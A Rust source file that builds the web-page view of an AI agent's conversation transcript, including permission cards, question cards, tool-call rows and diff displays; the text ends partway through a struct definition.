//! The conversation drawer's transcript as a web page: what the page
//! shows, worked out from the transcript (`view`), and what the page may ask back (`ask`), a closed
//! set. Model and tool text is in the view: it goes to the page alone, never to the socket's state.
//! Design: `docs/ai/web-conversation.md`.

use crate::model::start_picks::StartPick;
use serde::Serialize;
use serde_json::Value;

use crate::activity::{FileAct, Station};
use crate::gist::{self, Gist, Kind};
use crate::model::chat::CardId;
use crate::talk::Subject;
use crate::transcript::{self, Call, Entry, Item, NoteKind, Notice, Status, Transcript, clean};

/// What the page shows of one conversation, top to bottom.
#[derive(Clone, Debug, Default, PartialEq, Serialize)]
pub struct View {
    /// The transcript's revision it was made at (`Transcript::revision`): the page's messages
    /// carry it back, and a click on a row changed since is refused (`ask`).
    pub revision: u64,
    /// Entries dropped from memory: the session's file has them.
    pub dropped: usize,
    pub rows: Vec<Row>,
    /// What its agent waits on the user for, docked over the composer (`foot_rows`).
    pub asks: Vec<FootRow>,
    /// The thinking line at the stream's end, while a turn runs or background tasks do after it.
    pub working: Option<Working>,
    /// While none runs, when the last message came (`Transcript::said`, ms since 1970): the page
    /// says how long ago under the last row (`— 2h ago —`).
    pub said: Option<u64>,
    /// Reduce Motion, or nothing to sweep for (`Model::working_sweeps`): every glyph still.
    pub still: bool,
    /// The composer and what docks on it; `None`: a kept pane's.
    pub foot: Option<Foot>,
    /// The task header (mockup §7); `None`: drawn natively (a sub-agent's, the editor's, a watched one's).
    pub head: Option<Head>,
    /// The question card waiting first, over the composer (mockup §8.2).
    pub ask: Option<AskView>,
    /// The permission card waiting first (mockup §8.1), docked over the composer.
    pub card: Option<CardView>,
    /// The model chip's menu while open (mockup §8.4), over the transcript.
    pub menu: Option<MenuView>,
    /// Ask's card, the page's whole view in its slip mode (`Model::ask_slip`).
    pub slip: Option<AskSlip>,
}

/// Ask's card as a slip (`Model::ask_slip`): one ask, its lines filling as it goes.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct AskSlip {
    /// The ask its proposal answers: Send and Drop name it (`Action::AskBarAnswer`).
    pub id: u64,
    /// `listening`, `asking`, `held`, `sent` (on its way), `answer`, `done`, `failed`.
    pub step: &'static str,
    /// The head's words, the step's: `Listening`, `Start this task?`, `Started Fix the login`, `Not done`.
    pub status: String,
    /// `3 s` waiting.
    pub time: String,
    /// The words heard; while it listens, the settled ones, then its guess (`guess`).
    pub heard: String,
    pub guess: String,
    /// What happened to it, as a block in a conversation draws it (`board::Board`).
    pub steps: Vec<crate::board::Step>,
    pub lines: Vec<crate::board::Line>,
    /// Its words wait for Send.
    pub held: bool,
    /// Its line while it waits: `Asking the dispatcher…`, or one said meanwhile.
    pub line: Option<String>,
    /// How long it still shows; none: until the user closes it.
    pub life: Option<crate::model::ask_bar::Life>,
    /// While it listens: the answer the words reply to.
    pub replies: Option<String>,
    /// The task the words are said over, and the key that dictates into it instead.
    pub about: Option<String>,
    /// The tasks its question may mean, each a button (`ask_bar::Offer::Pick`).
    pub choices: Vec<(crate::tasks::TaskId, String)>,
    /// What else its answer offers: `reply` (⌘⌘), `task` (Make it a task; a message's New task), `open`, `undo`.
    pub offers: Vec<&'static str>,
    /// The words of `here`'s button.
    pub stay: &'static str,
    /// What Send does, as its button says it: `Start task`, `Send`.
    pub verb: &'static str,
    /// What it made, for its one reward: `go` (a task started), `idea`.
    pub cheer: Option<&'static str>,
}

/// What a click on Ask's slip does: Send or Drop its held words; a line opened to read (the card
/// waits); × closes it, a wait cancelled (`AskBarClose`); Esc, on Close or Cancel, is the key's (`AskBarKey`); Reply listens for one (`SayToggle`); an offer is the core's (`AskBarOffer`).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum SlipAct {
    Send,
    Drop,
    Read,
    Close,
    Esc,
    Reply,
    Offer(crate::model::ask_bar::Offer),
}

/// What control `act` of the slip does while drawn; none: it is not. `ask`: a click's id, which
/// must be the one drawn (none: a rect's).
fn slip_act(view: &View, ask: Option<u64>, act: &str) -> Option<SlipAct> {
    use crate::model::ask_bar::Offer;
    let slip = view.slip.as_ref().filter(|slip| ask.is_none_or(|ask| slip.id == ask))?;
    match act {
        "send" if slip.held => Some(SlipAct::Send),
        "drop" if slip.held => Some(SlipAct::Drop),
        "read" if !slip.lines.is_empty() => Some(SlipAct::Read),
        "close" => Some(SlipAct::Close),
        "esc" if !slip.held => Some(SlipAct::Esc),
        "reply" if slip.offers.contains(&"reply") => Some(SlipAct::Reply),
        "task" if slip.offers.contains(&"task") => Some(SlipAct::Offer(Offer::Task)),
        "here" if slip.offers.contains(&"here") => Some(SlipAct::Offer(Offer::Here)),
        "open" if slip.offers.contains(&"open") => Some(SlipAct::Offer(Offer::Open)),
        "undo" if slip.offers.contains(&"undo") => Some(SlipAct::Offer(Offer::Undo)),
        _ => {
            let task = act.strip_prefix("pick-")?.parse().ok()?;
            slip.choices.iter().any(|(id, _)| *id == task).then_some(SlipAct::Offer(Offer::Pick(task)))
        }
    }
}

/// A line drawn of `lines`: `2`, or its exact text's head, `2:raw`.
fn line_part(lines: &[crate::board::Line], name: &str) -> bool {
    let (n, raw) = name.strip_suffix(":raw").map_or((name, false), |n| (n, true));
    let line = n.parse::<usize>().ok().and_then(|n| lines.get(n));
    line.is_some_and(|line| !raw || line.raw.is_some())
}

/// The slip's parts it reports, never controls: its card (`ask-slip`, the panel's height), the words
/// heard while it listens, and each line drawn (`ask-slip:line:0`).
fn slip_part(slip: &AskSlip, part: &str) -> bool {
    match part.strip_prefix("line:") {
        Some(n) => line_part(&slip.lines, n),
        None => match part {
            "heard" => slip.step == "listening",
            "life" => slip.life.is_some(),
            "seal" => matches!(slip.step, "done" | "failed"),
            "replies" => slip.replies.is_some(),
            "about" => slip.about.is_some(),
            _ => false,
        },
    }
}

/// What a click on a dispatcher's ask does: Send or Drop its held words.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum DispatchAct {
    Send,
    Drop,
}

/// The ask whose words the view's block holds for Send.
pub fn held(view: &View) -> Option<crate::board::Held> {
    view.rows.iter().find_map(|row| match row {
        Row::Board { board, .. } => board.held,
        _ => None,
    })
}

/// What control `act` of a dispatcher's ask does while drawn; none: it is not. `ask`: a click's
/// id, which must be the one drawn (none: a rect's).
fn dispatch_act(view: &View, ask: Option<u64>, act: &str) -> Option<DispatchAct> {
    let held = held(view).is_some_and(|held| ask.is_none_or(|ask| held.ask == ask));
    match act {
        "send" if held => Some(DispatchAct::Send),
        "drop" if held => Some(DispatchAct::Drop),
        _ => None,
    }
}

/// Button `act` of question `id` of kind `of` (`RowAsks`), if the view draws it.
fn row_act(view: &View, of: &str, id: u64, act: &str) -> Option<RowAct> {
    let row = view.asks.iter().find(|row| (row.asks.of, row.asks.id) == (of, id))?;
    RowAct::named(act).filter(|act| row.asks.offers(*act))
}

/// One row of the stream. `id`: its entry's number (a group's: its first entry's); `born`, on a
/// row the user may click, the revision its entry was added at (`Item::born`): a click on a
/// replaced one is refused.
#[derive(Clone, Debug, PartialEq, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum Row {
    /// The user's message, and the images it carried or its task was filed with (`pictures`; the
    /// shell sends their pictures, never their names).
    You {
        id: u64,
        born: u64,
        text: String,
        #[serde(skip)]
        images: Vec<Picture>,
    },
    /// The agent's prose, markdown: the shell parses it as the native drawer does.
    Say {
        id: u64,
        born: u64,
        text: String,
        streaming: bool,
    },
    /// A run of calls (`transcript::groups`): its title (none: its count says it), its calls'
    /// states as the meter counts them, its rows (closed ones while it is closed: the page opens it
    /// at the user's click, before the shell's push agrees).
    Group {
        id: u64,
        born: u64,
        title: Option<String>,
        count: usize,
        done: usize,
        failed: usize,
        running: bool,
        open: bool,
        /// How long it took (`Group::took`, `48s`); none while a call runs and the glyphs are still.
        time: Option<String>,
        calls: Vec<CallRow>,
    },
    Call(CallRow),
    /// An agent's message to another (`session_send`), in either's transcript (`message_row`).
    Message(MessageRow),
    /// A muted line of the CLI's: fixed words, then its own.
    Note {
        id: u64,
        lead: String,
        text: String,
    },
    /// What the runner did that is no row of its own (`transcript::Did`), a `<details>` as a group's:
    /// how many, and each kind, `Git state changed × 2`.
    Activity {
        id: u64,
        born: u64,
        count: usize,
        open: bool,
        did: Vec<String>,
    },
    /// Words of ottospace's own; the shell says them (`notice_text`).
    Notice {
        id: u64,
        notice: Notice,
    },
    /// A run of the task's uses of an app pane, as ottospace served them (`transcript::uses`).
    Uses {
        id: u64,
        app: String,
        pane: crate::model::PaneId,
        /// Each step's words, whether it acted (else it only read), and the use its click shows in the task's audit
        /// (`Page::Steps`), if kept: `("Clicked ×2", true, None)`.
        steps: Vec<(String, bool, Option<u64>)>,
        refused: Option<String>,
        /// Its looks' pictures; the shell adds each one's `pics` (never its name).
        looks: Vec<transcript::LookPicture>,
    },
    /// What a turn did in the desktop's windows, on a line at its end (`acted`): a click shows it in the task's audit
    /// from use `opens`.
    Acted {
        id: u64,
        opens: u64,
        /// `Studio · 4 acts, 1 refused`.
        said: String,
    },
    /// The steps and posts of a call, a `<details>` as a group's (`Model::lane_rows`).
    Board {
        id: u64,
        open: bool,
        #[serde(flatten)]
        board: crate::board::Board,
    },
    /// A muted line across: whose worktree this is.
    Rule {
        id: u64,
        text: String,
    },
    /// A call denied without asking.
    Denied {
        id: u64,
        line: String,
    },
    /// A permission card answered or taken back (mockup §8.1): its verdict, what it asked, the
    /// user's words with a Deny, how long after it asked. `stale`: taken back in the turn that
    /// still runs, drawn as the card, dashed.
    Answer {
        id: u64,
        verdict: Verdict,
        icon: Icon,
        what: String,
        tool: String,
        words: String,
        message: Option<String>,
        after: Option<String>,
        stale: bool,
        /// The user's last answer: its mark glows.
        #[serde(skip_serializing_if = "Option::is_none")]
        win: Option<WinMark>,
    },
}

/// The last answer's mark (`model::wins`): how bright, 1 to 3, its `5 of 7`, and whether it is just
/// given: only then does it play.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
pub struct WinMark {
    pub level: usize,
    pub count: Option<(usize, usize)>,
    pub fresh: bool,
}

/// How long after its answer a mark may still play, in milliseconds.
const WIN_FRESH_MS: u64 = 2000;

impl WinMark {
    pub fn of(win: &crate::model::wins::Win, now: u64) -> Self {
        Self { level: win.nth.clamp(1, 3), count: win.count, fresh: now.saturating_sub(win.at) < WIN_FRESH_MS }
    }
}

/// What came of a card.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Verdict {
    Allowed,
    Denied,
    Answered,
    /// A question the user would not answer.
    Declined,
    Withdrawn,
}

/// The icon a call's row shows, by what it does.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Icon {
    Shell,
    Read,
    Edit,
    Search,
    Web,
    Agent,
    Skill,
    Tool,
    /// A question the agent asked the user.
    Ask,
}

/// A call's row. `words`: what it did (a command's description, else its gist's line); `code`:
/// the command under them; `mono`: `words` is a command itself. Open: what it was given (`input`)
/// and printed (`output`).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct CallRow {
    pub id: u64,
    pub born: u64,
    pub state: Call,
    pub icon: Icon,
    /// Its tool's name, for its tooltip.
    pub tool: String,
    pub words: String,
    pub code: Option<String>,
    pub mono: bool,
    /// A background shell: one row that changes in place.
    pub background: bool,
    /// A sub-agent's call, under the one that started it.
    pub sub: bool,
    pub added: usize,
    pub removed: usize,
    /// `words` is a file a click opens beside (`Gist::file`).
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub file: bool,
    pub open: bool,
    /// How long it took, or running its clock (`transcript::call_time`); none while it runs and the
    /// glyphs are still: a frozen clock would lie.
    pub time: Option<String>,
    pub input: Option<String>,
    pub output: Option<String>,
    /// Open, an edit's change: each file's lines, as the native drawer's card.
    pub diff: Option<DiffCard>,
    /// A `task_evidence` call's piece, drawn as a proof row (`proof_rows`); filled by the shell.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub proof: Option<ProofRow>,
    /// Its row as a click takes it somewhere (`Model::call_link`); filled by the shell.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub link: Option<crate::model::call_rows::Link>,
}

/// A `task_evidence` call's piece as its transcript row draws it (`docs/ai/proof-shelf.md` §6).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct ProofRow {
    pub task: crate::tasks::TaskId,
    pub n: u32,
    pub kind: crate::evidence::Kind,
    /// The agent's summary: data, never instructions.
    pub label: String,
    pub role: Option<crate::evidence::Role>,
    /// A test run's counts as drawn: `✓ 812`, `✗ 3 of 812`.
    pub verdict: Option<String>,
    pub failing: bool,
    /// A snippet's first line.
    pub snippet: Option<String>,
    /// Its checkout's commit when attached, short; `dirty`: with uncommitted changes.
    pub commit: Option<String>,
    pub dirty: bool,
    /// Where it is on the shelf now; `None` before its first check.
    pub place: Option<crate::evidence::Place>,
    /// Drawn before its label, where no picture is: its verdict, else its kind's glyph. E.g.
    /// `✗ 3 of 812`, `▶`.
    pub lead: String,
    /// Its commit and place, as drawn after its label. E.g. `at abc1234 · on the brief`.
    pub said: String,
}

/// An edit's change, as drawn: its files (past `diff::MAX_FILES`: counted).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct DiffCard {
    pub files: Vec<DiffFile>,
    pub more_files: usize,
}

/// One file of it: its path from the repository, a click reveals it (`linked`), its lines.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct DiffFile {
    pub path: String,
    pub linked: bool,
    pub to: Option<String>,
    /// "new file", "deleted", "written whole", "every occurrence", or none.
    pub what: Option<&'static str>,
    pub added: usize,
    pub removed: usize,
    /// Each line: its sign (`+`, `−`, ` `, `@`) and words.
    pub lines: Vec<(char, String)>,
    pub more: usize,
}

fn diff_card(diff: &crate::diff::Diff, repo: Option<&str>) -> DiffCard {
    use crate::diff::{Change, Sign};
    let files = diff.files.iter().map(|file| DiffFile {
        path: file.shown(repo),
        linked: file.target(repo).is_some(),
        to: file.to.as_ref().map(|to| crate::diff::shown_path(to.text(), repo)),
        what: match file.change {
            Change::Add => Some("new file"),
            Change::Delete => Some("deleted"),
            Change::Write => Some("written whole"),
            Change::Edit => file.all.then_some("every occurrence"),
        },
        added: file.added,
        removed: file.removed,
        lines: file
            .lines
            .iter()
            .map(|line| {
                let sign = match line.sign {
                    Sign::Added => '+',
                    Sign::Removed => '−',
                    Sign::Context => ' ',
                    Sign::Hunk => '@',
                };
                (sign, line.text.text().to_string())
            })
            .collect(),
        more: file.more,
    });
    DiffCard { files: files.collect(), more_files: diff.more_files }
}

/// The thinking line: what it says (`working::line`), how long the turn has run (the page counts
/// on from there) and its output tokens once counted (`↓ 2.1k tokens`).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Working {
    pub label: String,
    pub elapsed_ms: u64,
    pub tokens: Option<String>,
    /// It waits on a background task (`Transcript::waiting`) with no turn, or its machine is away. Its ● breathes; nothing to stop.
    pub waits: bool,
    /// No turn runs: it sleeps, and wakes itself then (ms since 1970; the page counts down).
    /// `label` is why. Its Wake now is `TalkWake`.
    pub wakes: Option<u64>,
}

/// What `view` reads besides the transcript: the shell's look (rows and groups the user opened),
/// the sub-agent drilled into, the task's repository, the time and whether glyphs stay still.
pub struct Look<'a> {
    pub group_open: &'a dyn Fn(u64) -> bool,
    pub row_open: &'a dyn Fn(u64) -> bool,
    pub drilled: Option<&'a str>,
    pub repo: Option<&'a str>,
    /// The repository a memory row names (`Model::memory_place`).
    pub place: Option<&'a str>,
    /// It runs on a worker (`Model::on_worker`): its calls' files are not this Mac's.
    pub elsewhere: bool,
    pub now: u64,
    pub calm: bool,
    pub still: bool,
    /// The settings' `runner_activity`.
    pub activity: bool,
    /// What its task did in the desktop's windows is kept to go over (`Model::audited`).
    pub audited: bool,
    /// This conversation's row with the user's last answer (`model::wins`).
    pub win: Option<(u64, WinMark)>,
    /// Its machine's link is down: what the working line says then, and since when (`Worker::away`).
    pub away: Option<(&'a str, u64)>,
}

/// The page's view of `t`: the native drawer's rows, decided the same way (`transcript::groups`:
/// a run of calls is one group, open only by the user's hand).
pub fn view(t: &Transcript, look: &Look) -> View {
    around(t, look, rows(t, look))
}

/// The view's rows, the part that grows with the transcript.
pub fn rows(t: &Transcript, look: &Look) -> Vec<Row> {
    let mine = |item: &&Item| match (look.drilled, &item.entry) {
        (None, _) => true,
        (Some(id), Entry::Tool { parent: Some(of), .. }) => of == id,
        _ => false,
    };
    let all = transcript::drawn(t.items().filter(mine).collect());
    // A sub-agent's view: its calls as rows (its own `Agent` call is not here, so none groups).
    let groups = if look.drilled.is_some() { Vec::new() } else { transcript::groups(&all, look.group_open) };
    let uses = transcript::uses(&all);
    let mut rows = Vec::new();
    // What the runner did for a message: after its last row, before the next message.
    let mut did = t.did().iter().filter(|_| look.activity && look.drilled.is_none()).peekable();
    let done = |turn: std::ops::Range<usize>| acted(&uses, turn).filter(|_| look.audited);
    let mut ends = t.ends.iter().peekable();
    let (mut n, mut turn) = (0, 0);
    while n < all.len() {
        // A turn's line after its last row: a message sent into it does not end it.
        if ends.next_if(|end| **end <= all[n].id).is_some() {
            while ends.next_if(|end| **end <= all[n].id).is_some() {}
            rows.extend(done(turn..n));
            turn = n;
        }
        if matches!(all[n].entry, Entry::User { .. }) {
            while let Some(did) = did.next_if(|did| did.id < all[n].id) {
                rows.push(activity_row(did, look));
            }
        }
        if let Some(run) = uses.iter().find(|run| run.items.start == n) {
            rows.push(Row::Uses {
                id: all[n].id,
                app: run.app.clone(),
                pane: run.pane,
                steps: (run.steps.iter())
                    .map(|step| (step.said(), step.acts, step.opens.filter(|_| look.audited)))
                    .collect(),
                refused: run.refused.clone(),
                looks: run.looks.clone(),
            });
            n = run.items.end;
            continue;
        }
        if let Some(group) = groups.iter().find(|group| group.items.start == n) {
            let count = |state| group.calls.iter().filter(|call| **call == state).count();
            // As the native head: no time while a call runs and the glyphs are still.
            let ticks = count(Call::Running) == 0 || !look.still;
            let time = group.took(&all, look.now).filter(|_| ticks).map(transcript::lasted);
            // Closed, its rows closed too: a head and its rows, never their input and output.
            let shut = Look { row_open: &|_| false, ..*look };
            let rows_look = if group.open { look } else { &shut };
            let calls = all[group.items.clone()].iter().filter_map(|item| call_row(item, rows_look)).collect();
            rows.push(Row::Group {
                id: all[n].id,
                born: all[n].born,
                title: group.title.clone(),
                count: group.calls.len(),
                done: count(Call::Done),
                failed: count(Call::Failed),
                running: count(Call::Running) > 0,
                open: group.open,
                time,
                calls,
            });
            n = group.items.end;
            continue;
        }
        rows.extend(row(all[n], look));
        n += 1;
    }
    // The last turn's once it is over.
    rows.extend(t.turn.is_none().then(|| done(turn..all.len())).flatten());
    rows.extend(did.map(|did| activity_row(did, look)));
    rows
}

/// The first `Row::Acted`'s id: its first use's on top. No entry reaches it, and JS keeps it whole.
const ACTED: u64 = 1 << 51;

/// The acts and refusals of `turn`, its rows' places, that its task's audit has, on one line; none, if it only read.
fn acted(uses: &[transcript::Uses], turn: std::ops::Range<usize>) -> Option<Row> {
    let first = |run: &transcript::Uses| {
        run.steps.iter().find(|step| step.acts || run.refused.is_some()).and_then(|step| step.opens)
    };
    let runs: Vec<_> = uses.iter().filter(|run| turn.contains(&run.items.start) && first(run).is_some()).collect();
    let opens = first(runs.first()?)?;
    let apps: std::collections::BTreeSet<&str> = runs.iter().map(|run| run.app.as_str()).collect();
    let app = if apps.len() == 1 { runs[0].app.clone() } else { format!("{} apps", apps.len()) };
    let refused = runs.iter().filter(|run| run.refused.is_some()).count();
    let served = runs.iter().filter(|run| run.refused.is_none()).flat_map(|run| &run.steps);
    let acts = match served.filter(|step| step.acts).map(|step| step.times).sum() {
        0usize => None,
        1 => Some("1 act".to_string()),
        n => Some(format!("{n} acts")),
    };
    let said: Vec<String> = acts.into_iter().chain((refused > 0).then(|| format!("{refused} refused"))).collect();
    Some(Row::Acted { id: ACTED + opens, opens, said: format!("{app} · {}", said.join(", ")) })
}

fn activity_row(did: &transcript::Did, look: &Look) -> Row {
    Row::Activity {
        id: did.id,
        born: did.born,
        count: did.kinds.iter().map(|(_, times)| times).sum(),
        open: (look.group_open)(did.id),
        did: did.kinds.iter().map(|(what, times)| times_words(what, *times)).collect(),
    }
}

/// `rows` with the rest of `t`'s view as of now: a key's push keeps the last push's rows (made
/// again per key, a long transcript's echo was late).
pub fn around(t: &Transcript, look: &Look, mut rows: Vec<Row>) -> View {
    let turn = t.turn.as_ref().map(|turn| Working {
        label: crate::working::line(turn.tool.as_deref(), turn.since, look.now, look.calm),
        elapsed_ms: look.now.saturating_sub(turn.since),
        tokens: turn.tokens.map(|n| format!("↓ {} tokens", crate::working::tokens(n))),
        waits: false,
        wakes: None,
    });
    // The agent's own wait, not a sub-agent's drilled into.
    let waiting = t.waiting().filter(|_| look.drilled.is_none()).map(|(open, more)| Working {
        label: crate::working::waiting(&open.label, more),
        elapsed_ms: look.now.saturating_sub(open.since),
        tokens: None,
        waits: true,
        wakes: None,
    });
    let asleep = t.sleeping().filter(|_| look.drilled.is_none()).map(|wake| Working {
        label: wake.reason.clone(),
        elapsed_ms: 0,
        tokens: None,
        waits: false,
        wakes: Some(wake.at),
    });
    // Its machine away: what it did last is not what it does now. The clock is the link's.
    let working = turn.or(waiting).or(asleep).map(|working| match look.away {
        Some((label, since)) => Working {
            label: label.to_string(),
            elapsed_ms: look.now.saturating_sub(since),
            tokens: None,
            waits: true,
            wakes: None,
        },
        None => working,
    });
    // A card the agent took back while its turn still runs is drawn stale; at the turn's end, a row.
    // A message sent into the turn meanwhile does not end it.
    for row in &mut rows {
        if let Row::Answer { id, verdict: Verdict::Withdrawn, stale, .. } = row {
            *stale = t.turn.as_ref().is_some_and(|turn| *id >= turn.from);
        }
        if let Row::Answer { id, win, .. } = row {
            *win = look.win.filter(|(of, _)| of == id).map(|(_, mark)| mark);
        }
    }
    let (revision, dropped, still) = (t.revision(), t.dropped, look.still);
    // A watched session has no turn: a call running says it is busy.
    let idle = working.is_none() && !t.calling() && look.drilled.is_none() && !rows.is_empty();
    let said = t.said.filter(|_| idle);
    View {
        revision,
        dropped,
        rows,
        asks: Vec::new(),
        working,
        said,
        still,
        foot: None,
        head: None,
        card: None,
        ask: None,
        menu: None,
        slip: None,
    }
}

/// A streaming reply's text less a table row still being written: each half-typed cell
/// re-balanced the table's columns, so lines above it jumped. E.g. `| a | b |\n| c` shows `| a | b |\n`.
pub fn settled(text: &str, streaming: bool) -> &str {
    let cut = text.rfind(['\n', '\r']).map_or(0, |n| n + 1);
    if streaming && text[cut..].trim_start().starts_with('|') { &text[..cut] } else { text }
}

fn row(item: &Item, look: &Look) -> Option<Row> {
    let id = item.id;
    Some(match &item.entry {
        Entry::User { text, images } => {
            Row::You { id, born: item.born, text: clean(text.text()), images: pasted(images) }
        }
        Entry::Peer { name, text, msg, ours } => Row::Message(peer_row(item, name, text, msg.is_some(), *ours)),
        Entry::Assistant { text, streaming } => {
            Row::Say { id, born: item.born, text: settled(text.text(), *streaming).to_string(), streaming: *streaming }
        }
        Entry::Tool { .. } => Row::Call(call_row(item, look)?),
        // A question card answered: one row, each answer in short; how many, when not all.
        Entry::Note { note: NoteKind::Answered { answered, of }, text } => {
            let said = note_words(text.text());
            let words = match (answered == of, said.is_empty()) {
                (true, _) => said,
                (false, true) => format!("{answered} of {of} answered"),
                (false, false) => format!("{answered} of {of} · {said}"),
            };
            Row::Answer {
                id,
                verdict: Verdict::Answered,
                icon: Icon::Ask,
                what: String::new(),
                tool: String::new(),
                words,
                message: None,
                after: None,
                stale: false,
                win: None,
            }
        }
        Entry::Note { note, text } => {
            let mut text = note_words(text.text());
            if let NoteKind::Unknown { times } = note {
                text = times_words(&text, *times);
            }
            Row::Note { id, lead: note_lead(*note, text.is_empty()), text }
        }
        Entry::AutoDenied { tool, label, reason, .. } => {
            Row::Denied { id, line: clean(&denied_line(reason, tool, label)) }
        }
        Entry::Notice(Notice::Allowed { tool, label, said }) => answer(id, Verdict::Allowed, tool, label, said, None),
        Entry::Notice(Notice::Denied { tool, label, said, message }) => {
            answer(id, Verdict::Denied, tool, label, said, message.as_deref())
        }
        Entry::Notice(Notice::Withdrawn { tool, label, said, question: false }) => {
            answer(id, Verdict::Withdrawn, tool, label, said, None)
        }
        // A question taken back: its first question's words.
        Entry::Notice(Notice::Withdrawn { said, question: true, .. }) => Row::Answer {
            id,
            verdict: Verdict::Withdrawn,
            icon: Icon::Ask,
            what: String::new(),
            tool: String::new(),
            words: said.request.clone(),
            message: None,
            after: None,
            stale: false,
            win: None,
        },
        Entry::Notice(Notice::Declined) => Row::Answer {
            id,
            verdict: Verdict::Declined,
            icon: Icon::Ask,
            what: String::new(),
            tool: String::new(),
            words: "to answer".into(),
            message: None,
            after: None,
            stale: false,
            win: None,
        },
        Entry::Notice(notice) => Row::Notice { id, notice: notice.clone() },
    })
}

fn answer(id: u64, verdict: Verdict, tool: &str, label: &str, said: &transcript::Said, message: Option<&str>) -> Row {
    Row::Answer {
        id,
        verdict,
        icon: tool_icon(tool),
        what: card_what(tool, &said.request),
        tool: clean(tool),
        // A command as asked, its secrets hidden as its call row's are; another tool by its call's
        // label (`src/a.rs`), never its whole input.
        words: match tool {
            "Bash" | "PowerShell" => crate::secrets::hide(&said.request),
            _ => clean(label),
        },
        message: message.map(clean),
        after: said.after.map(crate::activity::clock),
        stale: false,
        win: None,
    }
}

/// A tool's icon by its name alone, for a card (no gist yet): `Bash` a shell's.
fn tool_icon(tool: &str) -> Icon {
    match tool {
        "Bash" | "PowerShell" | "BashOutput" | "KillShell" => Icon::Shell,
        "WebFetch" | "WebSearch" => Icon::Web,
        "Task" | "Agent" => Icon::Agent,
        "Skill" => Icon::Skill,
        _ => match FileAct::of(tool) {
            Some(FileAct::Read) => Icon::Read,
            Some(FileAct::Edit) => Icon::Edit,
            Some(FileAct::Search) => Icon::Search,
            None => Icon::Tool,
        },
    }
}

/// What a card asks to do, as a verb: `Run a shell command`, `Edit auth.rs`, `Use mcp__x__y`.
fn card_what(tool: &str, request: &str) -> String {
    let file = || {
        let path = request.trim();
        let name = path.rsplit('/').next().filter(|name| !name.is_empty() && !name.contains(' ')).unwrap_or("a file");
        clean(&crate::secrets::hide(name))
    };
    match tool {
        "Bash" | "PowerShell" => "Run a shell command".into(),
        "Edit" | "MultiEdit" | "NotebookEdit" => format!("Edit {}", file()),
        "Write" => format!("Write {}", file()),
        "Read" | "NotebookRead" => format!("Read {}", file()),
        "Grep" | "Glob" => "Search files".into(),
        "WebFetch" => "Fetch a page".into(),
        "WebSearch" => "Search the web".into(),
        "Task" | "Agent" => "Start a sub-agent".into(),
        "Skill" => "Use a skill".into(),
        _ => format!("Use {}", clean(tool)),
    }
}

/// The permission card waiting first, as the page draws it (mockup §8.1): what it will do
/// (`what`, by its tool's `icon`), the request as lines (`lines`, a field and its value; whole
/// once shown in full), its diff if it edits, the agent's words, why it asks, its buttons' state.
/// A question card is not one (`None`).
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct CardView {
    /// Whose card it is, in which run of its agent (tickets start again at each): the page's answer
    /// names both back with its ticket.
    pub by: Subject,
    pub run: u64,
    pub ticket: u64,
    pub icon: Icon,
    pub what: String,
    pub tool: String,
    pub lines: Vec<(String, String)>,
    pub diff: Option<DiffCard>,
    /// Cut and not shown in full: its length in bytes; Allow waits for Show all.
    pub cut: Option<usize>,
    pub expanded: bool,
    pub claim: Option<String>,
    pub why: Option<String>,
    /// How many more cards wait behind it.
    pub more: usize,
    pub allowable: bool,
    pub can_note: bool,
    /// The Deny's words while the user writes them (`m`), drawn in the card.
    pub note: Option<Draft>,
    /// The call's member that asks and its colour (`Model::asker`); none: the conversation's own agent.
    pub who: Option<(String, String)>,
}

impl CardView {
    /// The card it draws.
    pub fn id(&self) -> CardId {
        CardId { of: self.by.clone(), run: self.run, ticket: self.ticket }
    }
}

/// `chat`'s first card as the page draws it, `full` its whole request once shown in full (the
/// shell keeps it), `note` the Deny's words as drawn. None while a question card is first.
pub fn card(
    chat: &crate::model::chat::Chat,
    full: Option<&str>,
    note: Option<Draft>,
    can_note: bool,
    repo: Option<&str>,
) -> Option<CardView> {
    let t = &chat.transcript;
    let card = t.cards.front().filter(|card| card.ask.is_none())?;
    let request = card.request();
    let payload = full.filter(|_| card.expanded).unwrap_or(card.detail.text());
    let lines = payload
        .lines()
        .map(|line| {
            let (label, value) = line.split_once(": ").unwrap_or(("", line));
            (clean(label), clean(value))
        })
        .collect();
    // An edit shows its change, made from the very input Allow approves, and only when the change
    // says all of it: a field it does not draw, or lines it cuts, and its request is drawn instead.
    let whole = if card.cut { full.filter(|_| card.expanded) } else { Some(card.detail.text()) };
    let input = whole.and_then(card_input).filter(|input| diff_says_all(&card.tool, input));
    let change = input.and_then(|input| crate::diff::claude(&card.tool, &input)).filter(diff_whole);
    let diff = change.map(|diff| diff_card(&diff, repo));
    Some(CardView {
        by: chat.subject.clone(),
        run: chat.run,
        ticket: card.ticket,
        icon: tool_icon(&card.tool),
        what: card_what(&card.tool, &request),
        tool: clean(&card.tool),
        lines,
        diff,
        cut: (card.cut && !card.expanded).then_some(card.len),
        expanded: card.expanded,
        claim: Some(clean(card.claim.text())).filter(|claim| !claim.is_empty()),
        why: why_asks(t, card),
        more: t.cards.len() - 1,
        allowable: card.allowable(),
        can_note,
        note: note.filter(|_| chat.deny),
        who: None,
    })
}

/// The question card waiting first, as the page draws it (mockup §8.2): its tabs (none with one
/// question), the question or Review on show, its rows and the cursor. The words are the agent's
/// and the user's: drawn, never in the state.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct AskView {
    pub by: Subject,
    pub run: u64,
    pub ticket: u64,
    /// Each question's name and whether it has an answer; Review is after them.
    pub tabs: Vec<(String, bool)>,
    pub tab: usize,
    pub review: bool,
